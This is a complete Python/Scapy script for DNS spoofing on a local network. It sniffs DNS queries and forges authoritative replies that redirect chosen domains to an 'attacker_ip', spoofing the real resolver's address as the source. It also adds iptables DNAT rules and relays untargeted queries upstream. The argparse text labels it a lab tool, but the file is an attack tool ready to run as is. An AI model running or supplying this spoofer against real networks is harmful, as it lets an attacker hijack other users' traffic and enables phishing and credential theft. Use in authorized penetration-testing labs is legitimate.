#!/usr/bin/env python3
"""
DNS spoofer Layer 2
"""
from __future__ import annotations
import secrets
import os
import json
import signal
import argparse
import time
import logging
from typing import Optional, Dict, List

# Scapy imports
from scapy.all import (
    sniff, sendp,
    Ether, IP, UDP,
    DNS, DNSQR, DNSRR,
    getmacbyip, arping, sr1, RandShort,
)

# Silence verbose scapy warnings
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

# ---------------------------
# Helper: iptables management
# ---------------------------
def add_iptables_rules(iface: str, attacker_ip: str) -> None:
    """
    Insert NAT/forward rules to redirect DNS (UDP/TCP 53) entering on 'iface' to the attacker's IP. Uses os.system() to execute the same shell commands.
    """
    print(f"[+] Adding iptables rules (DNAT -> {attacker_ip}) on iface {iface}")
    cmds = [
        f"iptables -t nat -I PREROUTING -i {iface} -p udp --dport 53 -j DNAT --to-destination {attacker_ip}",
        f"iptables -t nat -I PREROUTING -i {iface} -p tcp --dport 53 -j DNAT --to-destination {attacker_ip}",
        f"iptables -I FORWARD -i {iface} -p udp -d {attacker_ip} --dport 53 -j ACCEPT",
        f"iptables -I FORWARD -i {iface} -p tcp -d {attacker_ip} --dport 53 -j ACCEPT",
    ]
    for c in cmds:
        print("  ->", c)
        os.system(c)
    print("[+] iptables rules added\n")


def remove_iptables_rules(iface: str, attacker_ip: str) -> None:
    """
    Remove the rules added by add_iptables_rules.
    """
    print(f"[-] Removing iptables rules for {attacker_ip} on iface {iface}")
    cmds = [
        f"iptables -t nat -D PREROUTING -i {iface} -p udp --dport 53 -j DNAT --to-destination {attacker_ip}",
        f"iptables -t nat -D PREROUTING -i {iface} -p tcp --dport 53 -j DNAT --to-destination {attacker_ip}",
        f"iptables -D FORWARD -i {iface} -p udp -d {attacker_ip} --dport 53 -j ACCEPT",
        f"iptables -D FORWARD -i {iface} -p tcp -d {attacker_ip} --dport 53 -j ACCEPT",
    ]
    for c in cmds:
        os.system(c)
    print("[+] iptables cleanup attempted\n")

# ---------------------------
# DNS Spoofer core
# ---------------------------
class DNSSpoofer:
    def __init__(self, iface: str, config_path: str, attacker_ip: str,
                 multi_send: int = 3, verbose: bool = False):
        self.iface = iface
        self.attacker_ip = attacker_ip
        self.multi_send = max(1, int(multi_send))
        self.verbose = verbose
        self.running = True

        # load config
        self.config = self._load_config(config_path)
        # expected keys: mode, domains, upstream_dns, forward_non_target, log_file
        self.mode = self.config.get("mode", "blacklist").lower()
        self.domains: List[str] = [d.lower().rstrip('.') for d in self.config.get("domains", [])]

        # If user put only attacker_ip in config, prefer that. Otherwise, use provided attacker_ip.
        cfg_attacker = self.config.get("attacker_ip")
        if cfg_attacker:
            self.attacker_ip = cfg_attacker

        self.upstream_dns: Optional[str] = self.config.get("upstream_dns")
        self.forward_non_target: bool = bool(self.config.get("forward_non_target", False))
        self.log_file: str = self.config.get("log_file", "dns_spoof.log")

        # logging to file + stdout
        logging.basicConfig(
            level=logging.DEBUG if verbose else logging.INFO,
            format='[%(asctime)s] %(message)s',
            handlers=[logging.StreamHandler(), logging.FileHandler(self.log_file)]
        )
        logging.info(f"Loaded config: mode={self.mode}, attacker_ip={self.attacker_ip}, forward_non_target={self.forward_non_target}")

    def _load_config(self, path: str) -> Dict:
        try:
            with open(path, "r") as f:
                return json.load(f)
        except Exception as e:
            logging.error(f"Failed to load config {path}: {e}")
            return {}

    def _domain_matches(self, qname: str) -> bool:
        """
        Return True if the qname should be SPOOFED according to mode/domains.
        - blacklist: spoof if qname matches any listed domain or its subdomains
        - whitelist: spoof everything except listed domains (and their subdomains)
        """
        q = qname.lower().rstrip('.')
        def listed():
            return any(q == d or q.endswith('.' + d) for d in self.domains)
        if self.mode == "blacklist":
            return listed()
        elif self.mode == "whitelist":
            return not listed()
        else:
            return listed()

    def _resolve_mac(self, ip_addr: str) -> Optional[str]:
        try:
            mac = getmacbyip(ip_addr)
            if mac:
                return mac
        except Exception:
            pass
        try:
            ans, _ = arping(ip_addr, iface=self.iface, timeout=1, verbose=False)
            if ans:
                return ans[0][1].hwsrc
        except Exception:
            pass
        return None

    def _forge_reply_l2(self, query_pkt) -> Optional[bytes]:
        if not (query_pkt.haslayer(DNS) and query_pkt.haslayer(DNSQR) and query_pkt.haslayer(UDP)):
            return None

        qname = query_pkt[DNSQR].qname.decode() if isinstance(query_pkt[DNSQR].qname, bytes) else str(query_pkt[DNSQR].qname)
        qname = qname.rstrip('.')
        if not self._domain_matches(qname):
            return None  # not a target for spoofing

        victim_ip = query_pkt[IP].src
        victim_mac = self._resolve_mac(victim_ip)
        if not victim_mac:
            logging.debug(f"Can't resolve MAC for victim {victim_ip}; skipping")
            return None

        # Craft DNS answer (A record)
        answer = DNSRR(rrname=query_pkt[DNS].qd.qname, type='A', rdata=self.attacker_ip, ttl=300)
        dns_resp = DNS(
            id=query_pkt[DNS].id,
            qr=1, aa=1,
            rd=query_pkt[DNS].rd, ra=1,
            qd=query_pkt[DNS].qd,
            an=answer
        )

        # Build L2 packet: Ether(dst=victim_mac) / IP(src=original_dst, dst=victim) / UDP(sport=orig_dport, dport=orig_sport) / DNS(...)
        ether = Ether(dst=victim_mac)
        ip = IP(src=query_pkt[IP].dst, dst=victim_ip)  # keep src as the real DNS IP as seen by victim
        udp = UDP(sport=query_pkt[UDP].dport, dport=query_pkt[UDP].sport)
        forged = ether / ip / udp / dns_resp
        return forged

    def _forward_and_relay(self, query_pkt) -> None:
        """
        Forward non-spoofed query to upstream DNS and relay the reply back to the victim.
        """
        if not self.upstream_dns:
            return
        victim_ip = query_pkt[IP].src
        victim_mac = self._resolve_mac(victim_ip)
        if not victim_mac:
            return
        # Build an upstream query reusing the original DNS id
        try:
            upstream_q = IP(dst=self.upstream_dns) / UDP(sport=RandShort(), dport=53) / DNS(id=query_pkt[DNS].id, rd=1, qd=query_pkt[DNS].qd)
            resp = sr1(upstream_q, timeout=1, verbose=0)
            if resp and resp.haslayer(DNS):
                ether = Ether(dst=victim_mac)
                ip = IP(src=query_pkt[IP].dst, dst=victim_ip)
                udp = UDP(sport=query_pkt[UDP].dport, dport=query_pkt[UDP].sport)
                relay = ether / ip / udp / resp[DNS]
                sendp(relay, iface=self.iface, verbose=0)
        except Exception:
            pass

    def _pkt_handler(self, pkt) -> None:
        """
        Scapy sniff callback for incoming DNS queries.
        """
        if not (pkt.haslayer(DNSQR) and pkt.haslayer(UDP) and pkt[DNS].qr == 0):
            return
        try:
            qname = pkt[DNSQR].qname.decode() if isinstance(pkt[DNSQR].qname, bytes) else str(pkt[DNSQR].qname)
        except Exception:
            qname = str(pkt[DNSQR].qname)

        if self.verbose:
            logging.info(f"Query from {pkt[IP].src} for {qname}")

        forged = self._forge_reply_l2(pkt)
        if forged:
            for _ in range(self.multi_send):
                sendp(forged, iface=self.iface, verbose=0)
                time.sleep(0.01)
            logging.info(f"Spoofed {qname} -> {self.attacker_ip}")
        else:
            if self.forward_non_target:
                self._forward_and_relay(pkt)
            elif self.verbose:
                logging.debug(f"Not spoofed: {qname}")

    def start(self) -> None:
        logging.info(f"Starting DNS spoofer on iface {self.iface}")
        sniff(iface=self.iface, filter="udp port 53", store=False, prn=self._pkt_handler,
              stop_filter=lambda _: not self.running)

    def stop(self) -> None:
        logging.info("Stopping DNS spoofer")
        self.running = False

# ---------------------------
# CLI + signal handling
# ---------------------------
ARGS = None
SPOOFER: Optional[DNSSpoofer] = None

def _signal_handler(sig, frame):
    global SPOOFER, ARGS
    print("\n[!] Signal received, cleaning up...")
    if SPOOFER:
        SPOOFER.stop()
        if not ARGS.no_iptables:
            remove_iptables_rules(SPOOFER.iface, SPOOFER.attacker_ip)
    os._exit(0)

def parse_args():
    p = argparse.ArgumentParser(description="Lab DNS spoofer (L2) with blacklist/whitelist")
    p.add_argument("-i", "--iface", required=True, help="Interface to listen/send on (e.g., eth0)")
    p.add_argument("-c", "--config", default="dns_targets.json", help="JSON config file path")
    p.add_argument("--attacker-ip", required=False, help="Attacker IP.")
    p.add_argument("--multi-send", type=int, default=3, help="Number of times to send each spoofed reply")
    p.add_argument("--no-iptables", action="store_true", help="Do not auto-add DNAT iptables rules")
    p.add_argument("-v", "--verbose", action="store_true", help="Verbose output")
    return p.parse_args()

if __name__ == "__main__":
    ARGS = parse_args()
    signal.signal(signal.SIGINT, _signal_handler)
    signal.signal(signal.SIGTERM, _signal_handler)

    # Try to read attacker_ip from config if not passed on CLI
    config_data = {}
    try:
        with open(ARGS.config, "r") as f:
            config_data = json.load(f)
    except Exception as e:
        # If config missing and attacker-ip not provided, error out
        if not ARGS.attacker_ip:
            print(f"[!] Failed to read config '{ARGS.config}': {e}")
            print("[!] Provide --attacker-ip on the command line or add 'attacker_ip' to the config file.")
            raise SystemExit(1)
        # otherwise continue

    # Determine attacker_ip:
    attacker_ip = ARGS.attacker_ip or config_data.get("attacker_ip")
    if not attacker_ip:
        print("[!] attacker_ip not provided. Please set --attacker-ip or include 'attacker_ip' in the JSON config.")
        raise SystemExit(1)

    # Create spoofer.
    SPOOFER = DNSSpoofer(
        iface=ARGS.iface,
        config_path=ARGS.config,
        attacker_ip=attacker_ip,
        multi_send=ARGS.multi_send,
        verbose=ARGS.verbose
    )
    if not ARGS.no_iptables:
        add_iptables_rules(ARGS.iface, attacker_ip)
    try:
        SPOOFER.start()
    finally:
        SPOOFER.stop()
        if not ARGS.no_iptables:
            remove_iptables_rules(SPOOFER.iface, attacker_ip)